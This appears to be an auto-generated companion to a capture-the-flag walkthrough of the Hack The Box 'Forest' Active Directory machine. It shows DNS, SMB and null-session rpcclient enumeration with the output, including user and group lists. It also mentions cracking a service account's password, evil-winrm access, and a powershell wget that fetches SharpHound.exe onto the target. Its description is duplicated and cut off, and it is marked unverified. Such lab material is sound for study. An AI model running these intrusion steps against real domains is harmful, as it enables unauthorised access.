# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F0EB4A3BB15FF435`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Forest/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Forest/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Port scan 53/tcp dns Simple DNS Plus 88/tcp kerberos-sec 389/tcp ldap Microsoft Windows Active Directory LDAP 445/tcp SMB 3269/tcp tcpwrapped 5985/tcp http Microsoft HTTPAPI httpd 2.0 9389/tcp mc-nmf .NET Message Framing 47001/tcp http Service check port 53 dns: for port 445 SMB: Very sadly, we did not find anything. I can try to check over RPC to enumerate users. rpcclient -U "" -N {target_ip} Then we can crack it s3rvice and we can use evil-winrm to connect it. 3,shell as SYSTEM With my shell, I’ll run SharpHound to collect data for BloodHound. I’ve got a copy of Bloodhound on my machine (you can use git clone https://github.com/BloodHoundAD/BloodHound.git if you don’t). I’ll start a Python webserver in the Ingestors directory, and then load it in to my current session: powershell wget http://{target_ip}/SharpHound.exe -outfile SharpHound.exe Then we need to download to our loc

## Concept

1,Recon Port scan 53/tcp dns Simple DNS Plus 88/tcp kerberos-sec 389/tcp ldap Microsoft Windows Active Directory LDAP 445/tcp SMB 3269/tcp tcpwrapped 5985/tcp http Microsoft HTTPAPI httpd 2.0 9389/tcp mc-nmf .NET Message Framing 47001/tcp http Service check port 53 dns: for port 445 SMB: Very sadly, we did not find anything. I can try to check over RPC to enumerate users. rpcclient -U "" -N {target_ip} Then we can crack it s3rvice and we can use evil-winrm to connect it. 3,shell as SYSTEM With my shell, I’ll run SharpHound to collect data for BloodHound. I’ve got a copy of Bloodhound on my machine (you can use git clone https://github.com/BloodHoundAD/BloodHound.git if you don’t). I’ll start a Python webserver in the Ingestors directory, and then load it in to my current session: powershell wget http://{target_ip}/SharpHound.exe -outfile SharpHound.exe Then we need to download to our loc

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget, python, git, smbclient, impacket, bloodhound, evil-winrm, dig

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
dig  @{target_ip} htb.local

; > DiG 9.11.5-P4-5.1+b1-Debian > @{target_ip} htb.local
; (1 server found)
;; global options: +cmd
;; Got answer:
;; WARNING: .local is reserved for Multicast DNS
;; You are currently testing what happens when an mDNS query is leaked to DNS
;; ->>HEADER> DiG 9.11.5-P4-5.1+b1-Debian > @{target_ip} forest.htb.local
; (1 server found)
;; global options: +cmd
;; Got answer:
;; WARNING: .local is reserved for Multicast DNS
;; You are currently testing what happens when an mDNS query is leaked to DNS
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 12842
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4000
; COOKIE: ca9fa59dce2451be (echoed)
;; QUESTION SECTION:
;forest.htb.local.              IN      A

;; ANSWER SECTION:
forest.htb.local.       3600    IN      A       {target_ip}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -N -L //{target_ip}
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

smbmap -H {target_ip}
[+] Finding open SMB ports....
[+] User SMB session establishd on {target_ip}...
[+] IP: {target_ip}:445        Name: {target_ip}
        Disk                                                    Permissions
        ----                                                    -----------
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[$331000-VK4ADACQNUCA] rid:[0x463]
user:[SM_2c8eef0a09b545acb] rid:[0x464]
user:[SM_ca8c2ed5bdab4dc9b] rid:[0x465]
user:[SM_75a538d3025e4db9a] rid:[0x466]
user:[SM_681f53d4942840e18] rid:[0x467]
user:[SM_1b41c9286325456bb] rid:[0x468]
user:[SM_9b69f1b9d2cc45549] rid:[0x469]
user:[SM_7c96b981967141ebb] rid:[0x46a]
user:[SM_c75ee099d0a64c91b] rid:[0x46b]
user:[SM_1ffab36a2f5f479cb] rid:[0x46c]
user:[HealthMailboxc3d7722] rid:[0x46e]
user:[HealthMailboxfc9daad] rid:[0x46f]
user:[HealthMailboxc0a90c9] rid:[0x470]
user:[HealthMailbox670628e] rid:[0x471]
user:[HealthMailbox968e74d] rid:[0x472]
user:[HealthMailbox6ded678] rid:[0x473]
user:[HealthMailbox83d6781] rid:[0x474]
user:[HealthMailboxfd87238] rid:[0x475]
user:[HealthMailboxb01ac64] rid:[0x476]
user:[HealthMailbox7108a4e] rid:[0x477]
user:[HealthMailbox0659cc1] rid:[0x478]
user:[sebastien] rid:[0x479]
user:[lucinda] rid:[0x47a]
user:[svc-alfresco] rid:[0x47b]
user:[andy] rid:[0x47e]
user:[mark] rid:[0x47f]
user:[santi] rid:[0x480]
user:[ahmad] rid:[0x2581]

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[Organization Management] rid:[0x450]
group:[Recipient Management] rid:[0x451]
group:[View-Only Organization Management] rid:[0x452]
group:[Public Folder Management] rid:[0x453]
group:[UM Management] rid:[0x454]
group:[Help Desk] rid:[0x455]
group:[Records Management] rid:[0x456]
group:[Discovery Management] rid:[0x457]
group:[Server Management] rid:[0x458]
group:[Delegated Setup] rid:[0x459]
group:[Hygiene Management] rid:[0x45a]
group:[Compliance Management] rid:[0x45b]
group:[Security Reader] rid:[0x45c]
group:[Security Administrator] rid:[0x45d]
group:[Excha

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
rpcclient $> querygroup 0x200   
        Group Name:     Domain Admins
        Description:    Designated administrators of the domain
        Group Attribute:7
        Num Members:1
rpcclient $> querygroupmem 0x200
        rid:[0x1f4] attr:[0x7]

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
rpcclient $> queryuser 0x1f4            
        User Name   :   Administrator
        Full Name   :   Administrator
        Home Drive  :
        Dir Drive   :
        Profile Path:
        Logon Script:
        Description :   Built-in account for administering the computer/domain
        Workstations:
        Comment     :
        Remote Dial :
        Logon Time               :      Fri, 20 Sep 2024 13:13:49 EDT
        Logoff Time              :      Wed, 31 Dec 1969 19:00:00 EST
        Kickoff Time             :      Wed, 31 Dec 1969 19:00:00 EST
        Password last set Time   :      Mon, 30 Aug 2021 20:51:59 EDT
        Password can change Time :      Tue, 31 Aug 2021 20:51:59 EDT
        Password must change Time:      Wed, 13 Sep 30828 22:48:05 EDT
        unknown_2[0..31]...
        user_rid :      0x1f4
        group_rid:      0x201
        acb_info :      0x00000010
        fields_present: 0x00ffffff
        logon_divs:     168
        bad_password_count:     0x00000000
        logon_count:    0x0000007d
        padding1[0..7]...
        logon_hrs[0..21]...

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Forest/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Forest/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
